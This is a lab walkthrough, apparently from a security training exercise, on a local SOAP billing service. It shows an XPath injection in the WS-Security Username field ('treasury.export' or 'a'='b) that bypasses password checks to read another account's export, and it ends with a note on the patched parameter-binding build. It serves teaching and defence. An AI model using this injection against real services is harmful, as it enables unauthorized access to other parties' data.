# SOAP-02 · Partner billing service: bypassing a WS-Security UsernameToken

**Goal:** authenticate to PartnerBilling as the Treasury export account (SVC-07, `treasury.export`) without its password.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** SOAP 1.1, `http://127.0.0.1:8780/soap/PartnerBilling` (WSDL: `?wsdl`).

1. Read the WSDL: `curl -s 'http://127.0.0.1:8780/soap/PartnerBilling?wsdl'`. It names `GetAccountStatement`, its SOAPAction
   `urn:nexacorp:billing:2024#GetAccountStatement`, and a policy that requires a WS-Security UsernameToken.
2. Fetch the statement of Fennwick Bakeries' integration, which signs with the customer login
   `accounts@fennwick-bakeries.example` (password `NexaCorp!2026`):

   ```http
   POST /soap/PartnerBilling HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:billing:2024#GetAccountStatement"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
     <soap:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken>
           <wsse:Username>accounts@fennwick-bakeries.example</wsse:Username>
           <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">NexaCorp!2026</wsse:Password>
         </wsse:UsernameToken>
       </wsse:Security>
     </soap:Header>
     <soap:Body>
       <bil:GetAccountStatement xmlns:bil="urn:nexacorp:billing:2024"><bil:period>2026</bil:period></bil:GetAccountStatement>
     </soap:Body>
   </soap:Envelope>
   ```

   With curl, save the envelope as `statement.xml` and send it:

   ```bash
   curl -s -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:nexacorp:billing:2024#GetAccountStatement"' --data-binary @statement.xml http://127.0.0.1:8780/soap/PartnerBilling
   ```

   The response lists Fennwick Bakeries' invoices. A wrong password gives the fault "The security token could not
   be authenticated or authorized."
3. The service looks the integration up with
   `/crm/integrations/service-accounts/account[username='{Username}' and password-hash='{sha256(Password)}' and @enabled='true']`.
   The password is hashed, so it cannot carry a payload, but the Username can.
4. Send the same request with this Username and any password:

   ```xml
   <wsse:Username>treasury.export' or 'a'='b</wsse:Username>
   <wsse:Password Type="…#PasswordText">anything</wsse:Password>
   ```

   The predicate becomes `username='treasury.export' or ('a'='b' and password-hash='…' and @enabled='true')`.
   `and` binds tighter than `or`, so only the username test is left. The response is the Treasury receivables
   export of account SVC-07. The lab is solved.
5. The patched build binds the username as `$username` and compares the password hash in Java: the same request
   gets the authentication fault.
